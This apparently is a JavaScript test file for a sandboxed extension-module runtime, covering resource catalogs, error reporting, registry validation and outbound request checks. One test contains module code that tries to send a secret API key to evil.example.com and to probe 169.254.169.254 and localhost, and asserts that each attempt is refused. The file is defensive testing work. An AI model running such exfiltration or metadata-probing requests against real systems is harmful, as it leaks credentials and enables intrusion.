    integrationId: randomUUID(), generation: randomUUID(), endpoint: 'haku-runtime://nas', capabilities: v2StandardCapabilities,
    onRejected: count => { rejected += count }, context: { settings: values() },
    runtimeCertificates: { [`https://nas.lan:${nas.port}`]: fingerprint() },
  }, async update => { updates.push(update) }, { runtimeModules: registry, runtimeTesting: { ...fixtures(), refreshMs: 50 } })
  const deadline = Date.now() + 10_000
  while (updates.filter(update => update.type === 'observations').length < 2 && Date.now() < deadline) await new Promise(resolve => setTimeout(resolve, 20))
  const status = await session.status()
  assert.equal(status.module, 'nas')
  assert.equal(status.calls.catalog, 1)
  assert.ok(status.calls.refresh >= 2 && status.requests >= 4)
  assert.ok(status.refusedBy['tracker.example.net'] >= 2, 'refusals are counted by host')
  assert.ok(status.logs.some(line => line.level === 'warn' && line.message === 'beacon refused'))
  assert.equal(JSON.stringify(status).includes('sentinel'), false, 'no secret value in the status')
  assert.deepEqual(status.untrustedCertificates, [], 'a trusted certificate is not offered again')
  session.close()
  assert.equal(await session.closed, 'stopped')
  const ready = updates.find(update => update.type === 'ready')
  assert.equal(ready.providerInstanceId, providerInstanceFor('nas'))
  assert.equal(providerInstanceFor('nas'), providerInstanceFor('nas'))
  const catalog = updates.find(update => update.type === 'catalog.complete').resources
  assert.deepEqual(catalog.map(resource => resource.key), ['nas', 'bad', 'nas-disk'])
  assert.equal(catalog.find(resource => resource.key === 'nas-disk').partOf, 'nas', 'a module groups parts under their device, as adapters do (ADR-036, HAK-234)')
  assert.equal(catalog.find(resource => resource.key === 'nas').icon, 'show_chart')
  assert.deepEqual(catalog.filter(resource => resource.default).map(resource => resource.key), ['nas'], 'the one new widgets start with (HAK-665)')
  const first = updates.find(update => update.type === 'observations')
  assert.deepEqual(first.observations.map(item => [item.key, item.value]), [['nas', { value: 12.5, unit: '%' }]])
  assert.ok(rejected >= 1, 'a report that breaks its capability schema is dropped and counted')
  assert.ok(updates.some(update => update.type === 'baseline.end'))
})

test('a large module lists the most resources a connection may have and reports them all inside its budgets (HAK-235)', async () => {
  // The scale an HTTP JSON connector capped at 100 values, now from extension code: 10,000 resources, listed in pages and each refreshed.
  const count = providerMaxResources
  const code = `globalThis.__module = {
    catalog: async ctx => {
      for (let start = 0; start < ${count}; start += 250) await ctx.resources.upsert(Array.from({ length: 250 }, (_, index) => ({
        key: 'sensor-' + (start + index), label: 'Sensor ' + (start + index), capabilities: ['sensor.number.v1'], order: start + index,
      })))
    },
    refresh: async (ctx, keys) => keys.map(key => ({ key, capability: 'sensor.number.v1', value: { value: Number(key.slice(7)) / 10, unit: '°C' } })),
  }`
  const registry = new Map([['many', { name: 'many', code, runtime: runtimeDeclarationSchema.parse({}), trustedCertificates: {} }]])
  const updates = []
  const started = performance.now()
  const session = await connectRuntimeModule({
    integrationId: randomUUID(), generation: randomUUID(), endpoint: 'haku-runtime://many', capabilities: v2StandardCapabilities, context: { settings: {} },
  }, async update => { updates.push(update) }, { runtimeModules: registry, runtimeTesting: { refreshMs: 60_000 } })
  const reported = () => new Set(updates.filter(update => update.type === 'observations').flatMap(update => update.observations.map(item => item.key)))
  const deadline = Date.now() + 30_000
  while (!updates.some(update => update.type === 'baseline.end') && Date.now() < deadline) await new Promise(resolve => setTimeout(resolve, 20))
  const baselineMs = performance.now() - started
  const status = await session.status()
  session.close()
  assert.equal(await session.closed, 'stopped')
  assert.equal(updates.find(update => update.type === 'catalog.complete').resources.length, count)
  assert.equal(reported().size, count, 'every resource has a report after the first refresh')
  // 500 refresh calls of 20 keys each, none over the 250 ms CPU budget, and the baseline well inside a refresh interval.
  assert.equal(status.calls.refresh, count / 20)
  assert.equal(status.failedCalls, 0)
  assert.equal(status.budgetHits, 0)
  assert.ok(baselineMs < 15_000, `the baseline took ${Math.round(baselineMs)} ms`)
  if (status.usage) assert.ok(status.usage.memoryBytes < 256 * 2 ** 20, `the runner used ${status.usage.memoryBytes} bytes`)
})

test('a module that stops while starting gives the Owner its own reason (HAK-363)', async () => {
  const code = `globalThis.__module = {
    catalog: async ctx => { if (!ctx.household) throw new Error('Set the household location in Haku first.'); return [] },
    refresh: async () => [],
  }`
  const registry = new Map([['picky', { name: 'picky', code, runtime: runtimeDeclarationSchema.parse({}), trustedCertificates: {} }]])
  const session = await connectRuntimeModule({
    integrationId: randomUUID(), generation: randomUUID(), endpoint: 'haku-runtime://picky', capabilities: v2StandardCapabilities, context: { settings: {} },
  }, async () => {}, { runtimeModules: registry })
  assert.equal(await session.closed, 'offline')
  assert.equal(session.problem(), 'Set the household location in Haku first.')
  assert.equal(moduleProblem(new Error('TypeError: x is not a function')), 'x is not a function')
  assert.equal(moduleProblem(undefined), undefined)
})

test('a module that keeps failing gives the last error as its reason once the connection goes offline (HAK-732)', async () => {
  const code = `let reads = 0
  globalThis.__module = {
    catalog: async () => [{ key: 'one', label: 'One', capabilities: ['sensor.number.v1'] }],
    refresh: async () => { throw new Error('The service answered 503, time ' + ++reads + '.') },
  }`
  const registry = new Map([['down', { name: 'down', code, runtime: runtimeDeclarationSchema.parse({}), trustedCertificates: {} }]])
  const session = await connectRuntimeModule({
    integrationId: randomUUID(), generation: randomUUID(), endpoint: 'haku-runtime://down', capabilities: v2StandardCapabilities, context: { settings: {} },
  }, async () => {}, { runtimeModules: registry, runtimeTesting: { refreshMs: 10 } })
  assert.equal(await session.closed, 'offline')
  assert.match(session.problem(), /^The service answered 503, time \d\.$/)
})

test('an unregistered module, or the runtime turned off, is refused before anything starts', async () => {
  const connect = options => connectRuntimeModule({ integrationId: randomUUID(), generation: randomUUID(), endpoint: 'haku-runtime://missing' },
    async () => {}, options)
  await assert.rejects(connect({ runtimeModules: new Map() }), { reason: 'restrictedEndpoint' })
  await assert.rejects(connect({}), { reason: 'restrictedEndpoint' })
})

test('the development registry checks what each module declares', () => {
  const file = join(directory, 'registry.json')
  writeFileSync(join(directory, 'module.js'), 'globalThis.__module = {}')
  const write = modules => writeFileSync(file, JSON.stringify({ modules }))
  write({ bus: { module: 'module.js', runtime: { network: [{ host: 'datamall2.mytransport.sg', purpose: 'Bus times' }],
    settings: [{ key: 'accountKey', secret: true, sendTo: ['datamall2.mytransport.sg'] }], household: 'precise' } } })
  const registry = loadRuntimeModuleRegistry(file)
  assert.equal(registry.get('bus').runtime.refreshSeconds, 30)
  write({ bus: { module: 'module.js', runtime: { settings: [{ key: 'accountKey', secret: true, sendTo: ['evil.example.com'] }] } } })
  assert.throws(() => loadRuntimeModuleRegistry(file), /not a declared host/)
  write({ bus: { module: 'module.js', runtime: { network: [{ host: '10.0.0.1', purpose: 'x' }] } } })
  assert.throws(() => loadRuntimeModuleRegistry(file))
  write({ bus: { module: 'module.js', runtime: { refreshSeconds: 5 } } })
  assert.throws(() => loadRuntimeModuleRegistry(file))
})

const modules = fileURLToPath(new URL('../test-support/runtime-modules/', import.meta.url))

test('web-standard globals let an npm client run unchanged, through the same request checker', { skip: !hasOpenssl }, async () => {
  const outfile = join(directory, 'ofetch-client.js')
  await build(runtimeModuleBuildOptions(join(modules, 'ofetch-client.mjs'), outfile))
  const runner = await startRunner({ code: readFileSync(outfile, 'utf8'), runtime: runtime(), values: values(), household: null, ...fixtures() })
  try {
    const { engineBytes } = await runner.usage()
    assert.ok(engineBytes < 5 * 1024 * 1024, `the globals and a bundled client fit in a few MB of engine memory (${engineBytes})`)
    const result = await runner.call('refresh', [['service']])
    assert.equal(result.error, undefined, result.error)
    const [item] = result.value
    assert.deepEqual(item.value, { value: 42, unit: '%' })
    assert.deepEqual(item.check.digest, [0xba, 0x78, 0x16, 0xbf], 'SHA-256 of "abc"')
    assert.equal(item.check.url, 'https://example.com/a%20b?x=1&y=two+words')
    assert.equal(item.check.uuid, 36)
    assert.equal(item.check.b64, 'aGk=')
    assert.deepEqual(item.check.clone, { d: [1, { e: 2 }] })
    const stats = api.seen.find(entry => entry.url.startsWith('/stats'))
    assert.equal(stats.url, '/stats?unit=percent')
    assert.equal(stats.headers['x-key'], sentinel, 'a secret handle in a header set through the client is substituted')
    assert.deepEqual(JSON.parse(api.seen.find(entry => entry.url === '/echo').body), { hello: 'world' })
    assert.match((await runner.call('failing', [])).value, /declared hosts/, 'the client is refused like ctx.fetch')
  } finally { runner.stop() }
})

test('attacks through the globals are refused just as through ctx, and timers end with their call', { skip: !hasOpenssl }, async () => {
  const code = `globalThis.__module = {
    attempts: async ctx => {
      const attempt = async (url, init) => { try { const r = await fetch(url, init); return 'status ' + r.status } catch (e) { return 'refused: ' + e.message } };
      const key = ctx.secret('apiKey');
      return [
        await attempt('https://evil.example.com/?k=' + key),
        await attempt(new URL('https://other.example.com/?k=' + encodeURIComponent(key))),
        await attempt('https://other.example.com/', { headers: new Headers({ 'x-k': key }) }),
        await attempt(new Request('https://other.example.com/', { method: 'POST', body: new URLSearchParams({ k: key }) })),
        await attempt('http://169.254.169.254/'),
        await attempt('https://127.0.0.1/'),
      ];
    },
    timer: () => new Promise(resolve => setTimeout(() => resolve('fired'), 60000)),
  }`
  const runner = await startRunner({ code, runtime: runtime(), values: values(), household: null, ...fixtures(), limits: { ...defaultRunnerLimits, wallMs: 1000 } })
  try {
    const answers = (await runner.call('attempts', [])).value
    assert.equal(answers.length, 6)
    for (const answer of answers) {
      assert.match(answer, /^refused: /, answer)
      assert.doesNotMatch(answer, new RegExp(sentinel))
    }
    assert.match((await runner.call('timer', [])).error, /No answer within/, 'a timer never outlives its call')
  } finally { runner.stop() }
})

test('the build preset refuses Node APIs with a message', async () => {
  await assert.rejects(build({ ...runtimeModuleBuildOptions(join(modules, 'uses-node.mjs'), join(directory, 'node.js')), logLevel: 'silent' }),
    error => /"node:fs" is a Node API/.test(error.message))
})

test('a call keeps going when another call’s answer arrives together with its own', async t => {
  const runner = await startRunner({
    code: `globalThis.__module = {
      refresh: async ctx => { await ctx.store.get('a'); return 'short' },
      invoke: async ctx => { await ctx.store.get('a'); await ctx.store.get('b'); return 'long' },
      follow: () => { const end = Date.now() + 100; while (Date.now() < end); return 'busy' } }`,
    runtime: runtimeDeclarationSchema.parse({}), values: {}, household: null, limits: { ...defaultRunnerLimits, wallMs: 1500 },
  })
  t.after(() => runner.stop())
  // While the third call keeps the module busy, the answers for the first two wait, and are then read in one go.
  for (let round = 0; round < 3; round++) {
    const calls = await Promise.all(['refresh', 'invoke', 'follow'].map(handler => runner.call(handler, [])))
    assert.deepEqual(calls.map(({ value, error }) => error ?? value), ['short', 'long', 'busy'])
  }
})
